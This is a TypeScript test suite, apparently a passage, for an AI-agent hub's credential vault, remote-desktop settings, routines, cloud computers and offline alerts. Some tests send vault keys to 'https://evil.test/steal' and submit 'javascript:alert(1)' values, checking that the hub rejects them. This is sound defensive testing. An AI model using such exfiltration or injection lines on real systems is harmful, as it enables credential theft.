    await expect(agentApi.fillLogin("example.com")).rejects.toThrow(/no saved login for example.com/);
    await expect(agentApi.computer({ action: "fill_login", site: "zendesk.com", username: "x", password: "y" })).rejects.toThrow(/login_fill/);
    const denied = await agentApi.fillLogin("github.com");
    const before = calls.length;
    await owner.request("POST", `/api/approvals/${denied.approvalId}/decide`, { approve: false });
    await waitFor(() => calls.slice(before).some((c) => c.prompt.includes("Not allowed: don't use the GitHub login")));
  });
});

// Legacy host assignment and direct protocol attacks are covered by host-control-removed.test.ts.

describe("the Vault", () => {
  const PASSWORD = "Vault-Pa55word-xyz";
  const KEY = "sk_test_VAULTKEY_123456";
  const TOTP = "JBSWY3DPEHPK3PXP";
  const fills = () => did.filter((d) => d.op === "fill_login");
  const sent: { url: string; headers: Record<string, string> }[] = [];
  let loginId = "";
  let keyId = "";
  let other: WispClient;
  let otherId = "";
  /** everything people or agents could read back: chat, approvals, items, audit, the computer log, memory */
  const everything = async () =>
    JSON.stringify(await allMessages()) +
    JSON.stringify(await owner.request("GET", "/api/approvals")) +
    JSON.stringify(await owner.request("GET", "/api/vault/items")) +
    JSON.stringify(await owner.request("GET", "/api/vault/audit")) +
    JSON.stringify(hub.store.db.prepare("SELECT text FROM computer_log").all()) +
    JSON.stringify(await agentApi.vaultMine());

  beforeAll(async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    await owner.request("PATCH", `/api/agents/${agentId}`, { computerId: vm.id });
    const inner = hub.fetchImpl;
    hub.fetchImpl = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const u = String(input);
      if (!u.startsWith("https://api.shop.test/")) return inner(input, init);
      const headers = init?.headers as Record<string, string>;
      sent.push({ url: u, headers });
      // a careless API that echoes the key back
      return new Response(JSON.stringify({ ok: true, youSent: headers.Authorization }), { status: 200, headers: { "content-type": "application/json" } });
    }) as typeof fetch;
    const o = await owner.request("POST", "/api/agents", { handle: "orbit", name: "Orbit", harness: "custom", nodeId });
    otherId = o.id;
    other = new WispClient({ url, token: (await owner.request("POST", `/api/agents/${otherId}/token`)).token });
  });
  afterAll(() => {
    (hub.guard as unknown as { runs: Map<string, number[]> }).runs.clear();
  });

  it("keeps items sealed, and only owners add them", async () => {
    await expect(member.request("POST", "/api/vault/items", { type: "login", name: "Shop", site: "shop.test", password: "x" })).rejects.toThrow(/owner/);
    const login = await owner.request("POST", "/api/vault/items", { type: "login", name: "Shop admin", site: "https://www.shop.test/login", username: "admin@shop.test", password: PASSWORD, totp: `otpauth://totp/Shop?secret=${TOTP}` });
    expect(login).toMatchObject({ type: "login", site: "shop.test", username: "admin@shop.test", hasTotp: true, grants: [] });
    loginId = login.id;
    const key = await owner.request("POST", "/api/vault/items", { type: "credential", name: "Shop API", values: { API_KEY: KEY }, hosts: ["api.shop.test"] });
    expect(key).toMatchObject({ keys: ["API_KEY"], hosts: ["api.shop.test"] });
    keyId = key.id;
    await owner.request("POST", "/api/vault/items", { type: "note", name: "Return policy", body: "Refunds within 30 days." });
    const raw = JSON.stringify(hub.store.db.prepare("SELECT * FROM vault_items").all());
    expect(raw).not.toContain(PASSWORD);
    expect(raw).not.toContain(KEY);
    expect(raw).not.toContain(TOTP);
    // a member sees what there is, never a value
    const seen = JSON.stringify(await member.request("GET", "/api/vault/items"));
    expect(seen).toContain("Shop admin");
    expect(seen).not.toContain(PASSWORD);
  });

  it("lists items for an agent without values, and says which need asking", async () => {
    const mine = await agentApi.vaultMine();
    expect(mine.map((i) => [i.name, i.type, i.access])).toEqual(expect.arrayContaining([["Shop admin", "login", "ask"], ["Shop API", "credential", "ask"], ["Return policy", "note", "ask"]]));
    expect(mine.find((i) => i.name === "Shop admin")).toMatchObject({ ref: `vault:${loginId}`, site: "shop.test", source: "vault" });
    expect(JSON.stringify(mine)).not.toContain(PASSWORD);
  });

  it("asks before a login is used, fills it with a one-time code after a yes, and keeps the yes for a while", async () => {
    const asked = await agentApi.fillLogin("shop.test");
    expect(asked).toMatchObject({ status: "asked", message: expect.stringContaining("needs the Shop admin login from Me") });
    // asking again while the card waits doesn't put up another
    expect((await agentApi.fillLogin("shop.test")).approvalId).toBe(asked.approvalId);
    expect((await owner.request("GET", `/api/approvals/${asked.approvalId}`)).login).toMatchObject({ itemId: `vault:${loginId}`, source: "bubble", site: "shop.test" });
    expect(fills()).toHaveLength(4);
    const before = calls.length;
    await owner.request("POST", `/api/approvals/${asked.approvalId}/decide`, { approve: true });
    await waitFor(() => fills().length === 5);
    const filled = fills()[4].args[0] as { site: string; username: string; password: string; otp?: string };
    expect(filled).toMatchObject({ site: "shop.test", username: "admin@shop.test", password: PASSWORD });
    expect(filled.otp).toMatch(/^\d{6}$/);
    await waitFor(() => calls.slice(before).some((c) => c.prompt.includes("Bubble AI filled the Shop admin login")));
    expect(calls.slice(before).some((c) => c.prompt.includes(PASSWORD))).toBe(false);
    // the yes is kept in the database (a restart doesn't lose it) and runs out
    const g = hub.store.db.prepare("SELECT until FROM vault_grants WHERE item_ref = ? AND agent_id = ?").get(`vault:${loginId}`, agentId) as { until: string };
    expect(new Date(g.until).getTime()).toBeGreaterThan(Date.now());
    expect((await agentApi.fillLogin("shop.test")).status).toBe("filled");
  });

  it("uses a key it was given ahead of time in one request to its own host, hiding the key in the answer", async () => {
    await expect(member.request("PUT", `/api/vault/grants/vault:${keyId}/${agentId}`)).rejects.toThrow(/owner/);
    const granted = await owner.request("PUT", `/api/vault/grants/vault:${keyId}/${agentId}`);
    expect(granted.grants).toMatchObject([{ agentId, until: null }]);
    expect((await agentApi.vaultMine()).find((i) => i.name === "Shop API")?.access).toBe("granted");
    const r = await agentApi.vaultFetch({ item: "Shop API", url: "https://api.shop.test/orders", headers: { Authorization: "Bearer {{API_KEY}}" } });
    expect(sent.at(-1)!.headers.Authorization).toBe(`Bearer ${KEY}`);
    expect(r.response!.status).toBe(200);
    expect(r.response!.body).not.toContain(KEY);
    expect(r.response!.body).toContain("[hidden]");
    // never anywhere else, nor over plain http, nor in the address
    await expect(agentApi.vaultFetch({ item: "Shop API", url: "https://evil.test/steal", headers: { Authorization: "Bearer {{API_KEY}}" } })).rejects.toThrow(/only be sent to api.shop.test/);
    await expect(agentApi.vaultFetch({ item: "Shop API", url: "http://api.shop.test/x", headers: { Authorization: "Bearer {{API_KEY}}" } })).rejects.toThrow(/https/);
    await expect(agentApi.vaultFetch({ item: "Shop API", url: "https://api.shop.test/x?k={{API_KEY}}" })).rejects.toThrow(/not the address/);
    await expect(agentApi.vaultFetch({ item: "Shop API", url: "https://api.shop.test/x", headers: { Authorization: "Bearer {{NOPE}}" } })).rejects.toThrow(/has no NOPE/);
    expect(sent).toHaveLength(1);
  });

  it("runs one command with a key in its environment, sent apart from the command, and hides it in the output", async () => {
    const r = await agentApi.vaultRun(`vault:${keyId}`, "curl -H \"Authorization: Bearer $API_KEY\" https://api.shop.test");
    const run = did.filter((d) => d.op === "run").at(-1)!;
    expect(run.args[0]).not.toContain(KEY);
    expect(run.args[1]).toEqual({ API_KEY: KEY });
    expect(r.output).not.toContain(KEY);
    expect(r.output).toContain("[hidden]");
    // an agent can't put Vault values into a command itself
    await agentApi.computer({ action: "run", command: "env", secretEnv: { API_KEY: "mine" } } as never);
    expect(did.filter((d) => d.op === "run").at(-1)!.args).toEqual(["env"]);
  });

  it("hides known secrets in chat and memory, whoever writes them", async () => {
    const general = (await owner.channels()).find((c) => c.name === "general")!;
    await agentApi.send(general.id, `the key is ${KEY} and the password ${PASSWORD}`);
    const latest = (await owner.messages(general.id, { limit: 5 })).messages.map((m) => m.body).join("\n");
    expect(latest).toContain("the key is [hidden] and the password [hidden]");
    await owner.request("PUT", "/api/vault/note", { path: "shared/oops.md", content: `api key: ${KEY}` });
    expect((await owner.request("GET", "/api/vault/note?path=shared/oops.md")).content).not.toContain(KEY);
  });

  it("refuses once access is taken back, and another agent is asked for, not given", async () => {
    await owner.request("DELETE", `/api/vault/grants/vault:${keyId}/${agentId}`);
    await owner.request("DELETE", `/api/vault/grants/vault:${loginId}/${agentId}`);
    const refused = await agentApi.vaultFetch({ item: "Shop API", url: "https://api.shop.test/orders", headers: { Authorization: "Bearer {{API_KEY}}" } });
    expect(refused).toMatchObject({ status: "asked", message: expect.stringContaining("needs the Shop API key from Me") });
    expect((await agentApi.fillLogin("shop.test")).status).toBe("asked");
    expect(sent).toHaveLength(1);
    // the other agent never had it
    expect((await other.vaultMine()).every((i) => i.source !== "vault" || i.access === "ask")).toBe(true);
  });

  it("keeps connected keys out of the environment of agents that can use them through the Vault, and flags the rest", async () => {
    const DEPLOY = "dep_SECRET_connector_987654";
    const API = "api_SECRET_connector_123456";
    const plain = await owner.request("POST", "/api/agents", { handle: "plain", name: "Plain", harness: "custom", nodeId });
    // an agent set to work without any computer: nothing but its environment can carry a key for a command
    const pa = hub.store.agent(plain.id)!;
    hub.store.updateAgent(pa.id, { settings: { ...pa.settings, noShared: true } });
    const plainApi = new WispClient({ url, token: (await owner.request("POST", `/api/agents/${plain.id}/token`)).token });
    const deploy = await owner.request("POST", "/api/connectors", { kind: "secret", name: "Deploy key", env: { DEPLOY_TOKEN: DEPLOY }, agentIds: [agentId, plain.id] });
    const api = await owner.request("POST", "/api/connectors", { kind: "secret", name: "Shop key", env: { SHOP_TOKEN: API }, hosts: ["https://api.shop.test/v1"], agentIds: [agentId, plain.id] });
    // the API says who sees a key as plain text, for "This key is visible to the agent"
    expect(deploy).toMatchObject({ hosts: [], visibleTo: [plain.id] });
    expect(api).toMatchObject({ hosts: ["api.shop.test"], visibleTo: [] });
    const listed = await owner.request<any[]>("GET", "/api/connectors");
    expect(listed.find((c) => c.id === deploy.id).visibleTo).toEqual([plain.id]);
    expect(JSON.stringify(listed)).not.toContain(DEPLOY);
    // what goes to the device for a run: only the no-computer agent gets the key with no host
    const envOf = (id: string) => hub.connectors.specsFor(id).filter((c) => c.kind === "secret").map((c) => c.env);
    expect(envOf(agentId)).toEqual([]);
    expect(envOf(plain.id)).toEqual([{ DEPLOY_TOKEN: DEPLOY }]);
    expect(hub.connectors.promptSection(agentId)).toContain(`A key kept in the Vault, not in your environment: use it with vault_run (item "app:${deploy.id}"`);
    expect(hub.connectors.promptSection(plain.id)).toContain("A key in your environment: DEPLOY_TOKEN");
    expect(hub.connectors.promptSection(plain.id)).toContain(`vault_fetch (item "app:${api.id}"`);
    // vault_list says which is which
    expect((await agentApi.vaultMine()).find((i) => i.ref === `app:${deploy.id}`)).toMatchObject({ visible: false, keys: ["DEPLOY_TOKEN"] });
    expect((await plainApi.vaultMine()).find((i) => i.ref === `app:${deploy.id}`)).toMatchObject({ visible: true });
    // used without seeing it: a command on the VM, a request to its own host
    const ran = await agentApi.vaultRun(`app:${deploy.id}`, "deploy --token-from-env");
    expect(did.filter((d) => d.op === "run").at(-1)!.args[1]).toEqual({ DEPLOY_TOKEN: DEPLOY });
    expect(ran.output).not.toContain(DEPLOY);
    const fetched = await plainApi.vaultFetch({ item: "Shop key", url: "https://api.shop.test/v1/me", headers: { Authorization: "Bearer {{SHOP_TOKEN}}" } });
    expect(sent.at(-1)!.headers.Authorization).toBe(`Bearer ${API}`);
    expect(fetched.response!.body).not.toContain(API);
    await expect(plainApi.vaultFetch({ item: `app:${api.id}`, url: "https://evil.test/", headers: { Authorization: "Bearer {{SHOP_TOKEN}}" } })).rejects.toThrow(/only be sent to api.shop.test/);
    // a key it wasn't given isn't usable
    await expect(other.vaultRun(`app:${deploy.id}`, "env")).rejects.toThrow(/don't have the key/);
    // adding a host later takes it out of the plain agent's environment too
    expect(await owner.request("PATCH", `/api/connectors/${deploy.id}`, { hosts: ["deploy.shop.test"] })).toMatchObject({ visibleTo: [] });
    expect(envOf(plain.id)).toEqual([]);
    await owner.request("DELETE", `/api/connectors/${deploy.id}`);
    await owner.request("DELETE", `/api/connectors/${api.id}`);
  });

  it("keeps an audit line for every grant, use, refusal and take-back, with who and when", async () => {
    const lines = await owner.request<any[]>("GET", `/api/vault/audit?item=vault:${keyId}`);
    expect(lines.map((l) => l.action)).toEqual(expect.arrayContaining(["create", "grant", "use", "revoke", "asked"]));
    expect(lines.find((l) => l.action === "grant")).toMatchObject({ agentId, actorKind: "user", at: expect.any(String) });
    expect(lines.filter((l) => l.action === "use").map((l) => l.detail)).toEqual(expect.arrayContaining([expect.stringContaining("GET api.shop.test/orders → 200"), "ran curl → exit 0"]));
    await expect(member.request("GET", "/api/vault/audit")).rejects.toThrow(/owner/);
    const all = await everything();
    expect(all).not.toContain(PASSWORD);
    expect(all).not.toContain(KEY);
    expect(all).not.toContain(TOTP);
  });
});

describe("RustDesk", () => {
  it("shows the ID set up at the device to its owner only, until it's turned off there", async () => {
    const mine = async (who = owner) => (await who.request<any[]>("GET", "/api/nodes"))[0].capabilities;
    await fs.writeFile(path.join(nodeDir, "node.json"), JSON.stringify({ shareScreen: true, rustdesk: { id: "482117903" } }));
    await waitFor(async () => (await mine())?.rustdesk?.id === "482117903");
    const theirs = await mine(member);
    expect(theirs).toBeTruthy();
    expect(theirs.rustdesk).toBeUndefined();
    await fs.writeFile(path.join(nodeDir, "node.json"), JSON.stringify({ shareScreen: true }));
    await waitFor(async () => !(await mine())?.rustdesk);
  });

  it("keeps the app its owner already uses to themselves, and checks what they enter", async () => {
    await expect(owner.request("PATCH", `/api/nodes/${nodeId}`, { remoteDesktop: { app: "rdp", value: "javascript:alert(1)" } })).rejects.toThrow(/computer name or address/);
    await expect(member.request("PATCH", `/api/nodes/${nodeId}`, { remoteDesktop: { app: "anydesk", value: "123456789" } })).rejects.toThrow(/only the person who connected/);
    await owner.request("PATCH", `/api/nodes/${nodeId}`, { remoteDesktop: { app: "anydesk", value: "123456789" } });
    expect((await owner.request<any[]>("GET", "/api/nodes"))[0].remoteDesktop).toEqual({ app: "anydesk", value: "123456789" });
    expect((await member.request<any[]>("GET", "/api/nodes"))[0].remoteDesktop).toBeNull();
    await owner.request("PATCH", `/api/nodes/${nodeId}`, { remoteDesktop: null });
    expect((await owner.request<any[]>("GET", "/api/nodes"))[0].remoteDesktop).toBeNull();
  });

  it("saves one per app, and an app from before there could be several changes only the one it shows", async () => {
    const node = async (who = owner) => (await who.request<any[]>("GET", "/api/nodes"))[0];
    const save = (body: object, who = owner) => who.request("PATCH", `/api/nodes/${nodeId}`, body);
    const rustdesk = { app: "rustdesk", value: "482117903" };
    const anydesk = { app: "anydesk", value: "123456789" };
    const teamviewer = { app: "teamviewer", value: "987654321" };
    await expect(save({ remoteDesktops: [anydesk, { ...anydesk, value: "111222333" }] })).rejects.toThrow(/once/);
    await expect(save({ remoteDesktops: [anydesk, { app: "rdp", value: "javascript:alert(1)" }] })).rejects.toThrow(/computer name or address/);
    await expect(save({ remoteDesktops: [anydesk] }, member)).rejects.toThrow(/only the person who connected/);
    await save({ remoteDesktops: [rustdesk, anydesk] });
    expect(await node()).toMatchObject({ remoteDesktops: [rustdesk, anydesk], remoteDesktop: anydesk });
    expect((await node(member)).remoteDesktops).toEqual([]);
    await save({ remoteDesktop: teamviewer });
    expect((await node()).remoteDesktops).toEqual([teamviewer, rustdesk]);
    await save({ remoteDesktop: null });
    expect((await node()).remoteDesktops).toEqual([rustdesk]);
    await save({ remoteDesktops: [] });
    expect(await node()).toMatchObject({ remoteDesktops: [], remoteDesktop: null });
  });

  it("still reads the one app saved before there could be several", async () => {
    hub.store.db.prepare("UPDATE nodes SET remote_desktop_json = ? WHERE id = ?").run(JSON.stringify({ app: "vnc", value: "shop-pc.local" }), nodeId);
    expect((await owner.request<any[]>("GET", "/api/nodes"))[0]).toMatchObject({ remoteDesktop: { app: "vnc", value: "shop-pc.local" }, remoteDesktops: [{ app: "vnc", value: "shop-pc.local" }] });
  });
});

// Screen codes cannot re-enable personal control; see host-control-removed.test.ts.

describe("routines", () => {
  it("runs a routine on its schedule, once per minute, with its steps in the prompt", async () => {
    const r = await owner.request("POST", "/api/routines", { agentId, name: "Weekly reporting", steps: "1. Open the dashboard\n2. Export the CSV", schedule: "30 9 * * 1", timezone: "America/New_York" });
    expect(r).toMatchObject({ status: "ready", schedule: "30 9 * * 1" });
    await expect(owner.request("POST", "/api/routines", { agentId, name: "Bad", steps: "x", schedule: "every day" })).rejects.toThrow(/valid schedule/);

    const before = calls.length;
    // Monday 2026-10-12 09:30 in New York is 13:30 UTC
    await hub.routines.tick(new Date("2026-10-12T13:30:20Z"));
    await hub.routines.tick(new Date("2026-10-12T13:30:50Z"));
    await hub.routines.tick(new Date("2026-10-12T13:31:10Z"));
    await waitFor(() => calls.length > before);
    await new Promise((res) => setTimeout(res, 200));
    expect(calls.length - before).toBe(1);
    expect(calls.at(-1)!.prompt).toContain("## Routine to run now: Weekly reporting");
    expect(calls.at(-1)!.prompt).toContain("Export the CSV");
  });

  it("turns what a person showed into a task to write up, then a skill, never a routine", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm");
    const routinesBefore = (await owner.request<any[]>("GET", "/api/routines")).length;
    const before = calls.length;
    const r = await owner.request("POST", "/api/routines/teach", {
      agentId,
      name: "File expenses",
      computerId: vm.id,
      durationMs: 52_000,
      narration: "Receipts are in the shared inbox.",
      steps: [
        { at: 1200, kind: "click", x: 40, y: 80, element: { url: "https://expenses.example.com/", role: "button", name: "New expense", selector: "#new" } },
        { at: 4000, kind: "type", text: "receipts" },
        { at: 5000, kind: "key", keys: "Enter" },
      ],
    });
    expect(r).toMatchObject({ name: "File expenses", channelId: expect.any(String), messageId: expect.any(String), threadId: null, taskId: expect.any(String) });
    // nothing is kept as a note: a recording in the memory history couldn't be taken back
    expect(hub.vault(hub.store.agent(agentId)!.workspaceId).list((p) => p.startsWith(`agents/${agentId}/lessons/`))).toEqual([]);
    expect((await owner.request<any[]>("GET", "/api/routines")).length).toBe(routinesBefore);
    const task = await owner.request("GET", `/api/taught/${r.taskId}`);
    expect(task).toMatchObject({ status: "draft", recording: { name: "File expenses", on: { kind: "computer", computerId: vm.id } } });
    // what was clicked on a web page, not only where, and what was said as a note at the end
    expect(task.recording.steps).toMatchObject([
      { kind: "click", on: { role: "button", name: "New expense", selector: "#new", url: "https://expenses.example.com/" } },
      { kind: "fill", text: "receipts" },
      { kind: "key", keys: "Enter" },
      { kind: "note", text: "Receipts are in the shared inbox." },
    ]);
    await waitFor(() => calls.length > before);
    const prompt = calls.at(-1)!.prompt;
    expect(prompt).toContain("## Write up the task");
    expect(prompt).toContain("taught_plan");
    expect(prompt).toContain('clicked the button "New expense"');
    expect(prompt).toContain("Receipts are in the shared inbox.");

    await owner.request("PUT", `/api/taught/${r.taskId}/plan`, { plan: { name: "File expenses", steps: [{ id: "p1", say: "Open the shared inbox" }] } });
    const saved = await owner.request("POST", `/api/taught/${r.taskId}/save`);
    expect((await owner.request<any[]>("GET", "/api/skills")).find((s) => s.id === saved.skillId)).toMatchObject({ source: "learned", learnedBy: agentId, slug: "file-expenses" });
  });

  it("won't start teaching while saving skills is off", async () => {
    await owner.request("PUT", "/api/settings/agents", { learnSkills: false });
    try {
      await expect(owner.request("POST", "/api/routines/teach", { agentId, name: "Water plants", steps: [{ at: 0, kind: "click", x: 1, y: 1 }], durationMs: 1 })).rejects.toThrow(/Saving skills is off/);
    } finally {
      await owner.request("PUT", "/api/settings/agents", { learnSkills: true });
    }
  });

  it("turns routines older hubs left learning into skills", async () => {
    const ws = hub.store.agent(agentId)!.workspaceId;
    const userId = hub.store.members(ws).find((m) => m.role === "owner")!.id;
    const vault = hub.vault(ws);
    const author = { name: "test", email: "t@x" };
    const make = async (name: string, schedule: string | null) => {
      const slug = name.toLowerCase().replace(/\W+/g, "-");
      const notePath = `agents/${agentId}/routines/${slug}.md`;
      await vault.write(notePath.replace(/\.md$/, ".recording.md"), `# Recording: ${name}\n\n## Steps\n1. [0:01] clicked at (4, 8)\n`, author, "rec");
      await vault.write(notePath, `# ${name}\n\nlearning\n`, author, "note");
      return hub.store.createRoutine({ workspaceId: ws, agentId, name, notePath, schedule, timezone: "UTC", channelId: null, status: "learning", createdBy: { kind: "user", id: userId } });
    };
    const plain = await make("Old lesson", null);
    const timed = await make("Old timed lesson", "0 9 * * 1");
    await hub.routines.migrateLearning();

    expect(hub.store.routine(plain.id)).toBeUndefined();
    expect(hub.store.learningRoutines()).toEqual([]);
    const learned = hub.skills.learnedBy(ws, agentId);
    const old = learned.find((s) => s.name === "Old lesson")!;
    expect(old.content).toContain("clicked at (4, 8)");
    expect(old.agentIds).toContain(agentId);
    expect((await vault.read(`agents/${agentId}/skills/${old.slug}/SKILL.md`)).content).toContain("clicked at (4, 8)");
    // the one with a schedule keeps it, as a routine that follows the skill
    const kept = hub.store.routine(timed.id)!;
    const timedSkill = learned.find((s) => s.name === "Old timed lesson")!;
    expect(kept).toMatchObject({ status: "ready", schedule: "0 9 * * 1" });
    expect((await vault.read(kept.notePath)).content).toContain(`Follow the skill /${timedSkill.slug}.`);
  });

  it("keeps learning routines as they are while skills are off, and converts them when skills go on", async () => {
    const ws = hub.store.agent(agentId)!.workspaceId;
    const userId = hub.store.members(ws).find((m) => m.role === "owner")!.id;
    const vault = hub.vault(ws);
    const notePath = `agents/${agentId}/routines/off-lesson.md`;
    await vault.write(notePath.replace(/\.md$/, ".recording.md"), `# Recording: Off lesson\n\n## Steps\n1. [0:01] typed "hi"\n`, { name: "test", email: "t@x" }, "rec");
    await vault.write(notePath, `# Off lesson\n\nlearning\n`, { name: "test", email: "t@x" }, "note");
    const r = hub.store.createRoutine({ workspaceId: ws, agentId, name: "Off lesson", notePath, schedule: null, timezone: "UTC", channelId: null, status: "learning", createdBy: { kind: "user", id: userId } });

    await owner.request("PUT", "/api/settings/agents", { learnSkills: false });
    await hub.routines.migrateLearning(); // what a restart does
    expect(hub.store.routine(r.id)).toMatchObject({ status: "learning" });
    expect(hub.skills.learnedBy(ws, agentId).find((s) => s.name === "Off lesson")).toBeUndefined();
    // saving another setting while skills stay off doesn't convert it either
    await owner.request("PUT", "/api/settings/agents", { maxHops: 8 });
    expect(hub.store.routine(r.id)).toMatchObject({ status: "learning" });

    await owner.request("PUT", "/api/settings/agents", { learnSkills: true });
    expect(hub.store.routine(r.id)).toBeUndefined();
    expect(hub.skills.learnedBy(ws, agentId).find((s) => s.name === "Off lesson")!.content).toContain('typed "hi"');
    await owner.request("PUT", "/api/settings/agents", { maxHops: 6 });
  });
});

describe("importing existing agents", () => {
  it("brings a Hermes agent in with its soul and notes", async () => {
    const a = await owner.request("POST", "/api/agents/import", { nodeId, key: "hermes:default", handle: "machelper" });
    expect(a).toMatchObject({ handle: "machelper", name: "Mac Helper", harness: "hermes", nodeId });
    expect((await owner.readNote(`agents/${a.id}/SOUL.md`)).content).toContain("Warm and brief.");
    expect((await owner.readNote(`agents/${a.id}/imported/MEMORY.md`)).content).toContain("likes short answers");
    const sub = await owner.request("POST", "/api/agents/import", { nodeId, key: "claude-code:reviewer", handle: "reviewer" });
    expect(sub).toMatchObject({ harness: "claude-code", model: "opus", instructions: "You review pull requests carefully." });
    await expect(owner.request("POST", "/api/agents/import", { nodeId, key: "hermes:nope", handle: "nope" })).rejects.toThrow(/isn't on this device/);
  });
});

describe("Orgo", () => {
  it("checks the key, makes a cloud computer, and drives it with the hub's key", async () => {
    await expect(owner.request("POST", "/api/computers", { kind: "orgo", name: "Cloud" })).rejects.toThrow(/Orgo API key/);
    await expect(owner.request("PUT", "/api/settings/computers", { orgoApiKey: "sk_bad" })).rejects.toThrow(/didn't accept/);
    expect(await owner.request("PUT", "/api/settings/computers", { orgoApiKey: "sk_good" })).toMatchObject({ orgo: { configured: true, hint: "…good" }, defaults: { vmSize: "medium", controlIdleMinutes: 10 } });

    const cloud = await owner.request("POST", "/api/computers", { kind: "orgo", name: "Cloud" });
    expect(cloud).toMatchObject({ kind: "orgo", online: true, transport: "vnc", config: { computerId: "11111111-1111-4111-8111-111111111111", instanceId: "inst-1" } });
    const scout = await owner.request("POST", "/api/agents", { handle: "scout", name: "Scout", harness: "custom", nodeId, computerId: cloud.id });
    const scoutApi = new WispClient({ url, token: (await owner.request("POST", `/api/agents/${scout.id}/token`)).token });
    await scoutApi.computer({ action: "click", x: 640, y: 400, space: { width: 1280, height: 800 }, double: true });
    expect(orgoCalls.at(-1)).toMatchObject({ method: "POST", url: expect.stringContaining("/computers/11111111-1111-4111-8111-111111111111/click"), body: { x: 640, y: 400, button: "left", double: true } });
    await scoutApi.computer({ action: "key", keys: "Enter" });
    expect(orgoCalls.at(-1)!.body).toEqual({ key: "Return" });

    // the live view goes through the hub, which signs in to the screen itself: neither the API key nor the VNC password reaches browsers
    const view = await owner.request("POST", `/api/computers/${cloud.id}/view`);
    expect(view).toMatchObject({ transport: "vnc", direct: false, url: expect.stringMatching(new RegExp(`^/ws/computers/${cloud.id}/vnc\\?ticket=`)) });
    expect(JSON.stringify(view)).not.toContain("qa-vnc-secret-42");
    expect(JSON.stringify(await owner.request("GET", "/api/computers"))).not.toContain("sk_good");
    const ws = new WebSocket(url.replace("http", "ws") + view.url);
    const frames: Buffer[] = [];
    ws.on("message", (d) => frames.push(Buffer.from(d as Buffer)));
    const next = (n: number) => waitFor(() => (frames.length >= n ? frames[n - 1] : undefined));
    expect((await next(1)).toString()).toBe("RFB 003.008\n");
    ws.send("RFB 003.008\n");
    expect([...(await next(2))]).toEqual([1, 1]); // no password asked of the browser
    ws.send(Buffer.from([1]));
    expect([...(await next(3))]).toEqual([0, 0, 0, 0]);
    ws.send(Buffer.from([1, 3, 0, 0, 0, 0, 0, 5, 0, 3, 32])); // ClientInit and a picture request
    expect([...(await next(4))]).toEqual([1, 3, 0, 0, 0, 0, 0, 5, 0, 3, 32]); // through to the screen and back
    ws.close();

    await owner.request("DELETE", `/api/computers/${cloud.id}`);
    expect(orgoCalls.at(-1)).toMatchObject({ method: "DELETE" });
    expect((await owner.agents()).find((a) => a.id === scout.id)!.computerId).toBeNull();
  });
});

describe("where an agent's pointer is", () => {
  it("is a fraction of the picture it saw, the end of a drag, and nothing for actions with no place", () => {
    const space = { width: 1280, height: 800 };
    expect(pointOf({ action: "click", x: 640, y: 200, space })).toEqual({ x: 0.5, y: 0.25 });
    expect(pointOf({ action: "drag", x: 0, y: 0, toX: 1280, toY: 800, space })).toEqual({ x: 1, y: 1 });
    expect(pointOf({ action: "click", x: 5000, y: -5, space })).toEqual({ x: 1, y: 0 });
    expect(pointOf({ action: "click", x: 5, y: 5 })).toBeNull();
    expect(pointOf({ action: "type", text: "hi" })).toBeNull();
  });
});

describe("a computer whose device is offline", () => {
  it("tells the agent which one and since when, and its owner once", async () => {
    const vm = (await owner.request<any[]>("GET", "/api/computers")).find((c) => c.kind === "vm")!;
    await owner.request("PATCH", `/api/agents/${agentId}`, { computerId: vm.id });
    const alerts: string[] = [];
    const sendTo = hub.apns.sendTo.bind(hub.apns);
    hub.apns.sendTo = async (ws, user, payload) => (alerts.push(`${payload.aps.alert.title}: ${payload.aps.alert.body}`), sendTo(ws, user, payload));
    Object.assign(hub.absences, { awayMs: 60_000, backMs: 100 });
    // it breaks off: a device that's quit says so, and nobody needs to hear of that
    (daemon as any).ws.terminate();
    Object.assign(daemon, { stopped: true });
    await waitFor(() => !hub.isNodeOnline(nodeId));
    await expect(agentApi.computer({ action: "screenshot" })).rejects.toThrow(`${vm.name} is offline: box, the computer it runs on, went offline just now. Don't keep trying. Say so, and go on once it's back.`);
    expect(alerts).toEqual([]);
    // it has been away for a while
    hub.store.db.prepare("UPDATE device_absences SET since = ? WHERE node_id = ?").run(new Date(Date.now() - 35 * 60_000).toISOString(), nodeId);
    (hub.absences as any).timers.delete(nodeId);
    await expect(agentApi.computer({ action: "screenshot" })).rejects.toThrow(/went offline 35 min ago\. Me has been told\. Don't keep trying/);
    await expect(agentApi.computer({ action: "click", x: 1, y: 1 })).rejects.toThrow(/35 min ago/);
    expect(alerts).toEqual(["box is offline: Nova needs it. It went offline 35 min ago."]);
    daemon.start();
    await waitFor(() => hub.isNodeOnline(nodeId));
    await waitFor(() => alerts.length === 2);
    expect(alerts[1]).toBe("box is back online: It's connected again.");
    hub.apns.sendTo = sendTo;
  });
});
